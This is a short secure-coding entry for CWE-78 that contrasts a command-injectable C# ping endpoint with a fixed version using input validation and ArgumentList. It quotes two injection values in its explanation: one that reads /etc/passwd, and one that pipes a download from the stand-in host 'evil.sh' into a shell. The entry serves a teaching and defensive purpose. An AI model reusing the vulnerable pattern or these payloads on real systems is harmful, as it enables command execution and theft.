# CWE-78
applicability: native
context: System.Diagnostics.Process

## Vulnerable
```csharp
app.MapGet("/ping", (string host) =>
{
>>>     var psi = new ProcessStartInfo("/bin/sh", $"-c \"ping -c 1 {host}\"")
        { RedirectStandardOutput = true };
    using var p = Process.Start(psi)!;
    return p.StandardOutput.ReadToEnd();
});
```

## Secure
```csharp
var hostname = new Regex("^[A-Za-z0-9][A-Za-z0-9.-]{0,252}$", RegexOptions.Compiled);

app.MapGet("/ping", (string host) =>
{
+++     if (!hostname.IsMatch(host)) return Results.BadRequest();
+++     var psi = new ProcessStartInfo("ping") { RedirectStandardOutput = true, UseShellExecute = false };
+++     foreach (var arg in new[] { "-c", "1", "--", host }) psi.ArgumentList.Add(arg);
    using var p = Process.Start(psi)!;
    return Results.Text(p.StandardOutput.ReadToEnd());
});
```

## Why
The shell interprets `host`, so `8.8.8.8; cat /etc/passwd` or `$(curl evil.sh|sh)` runs arbitrary commands. (On Windows, `cmd.exe /c` has the same problem with `&` and `|`.)

## Fix
Start the program directly and add each argument via `ArgumentList` (no shell, no quoting problems). Validate with an allow-list and use `--`.
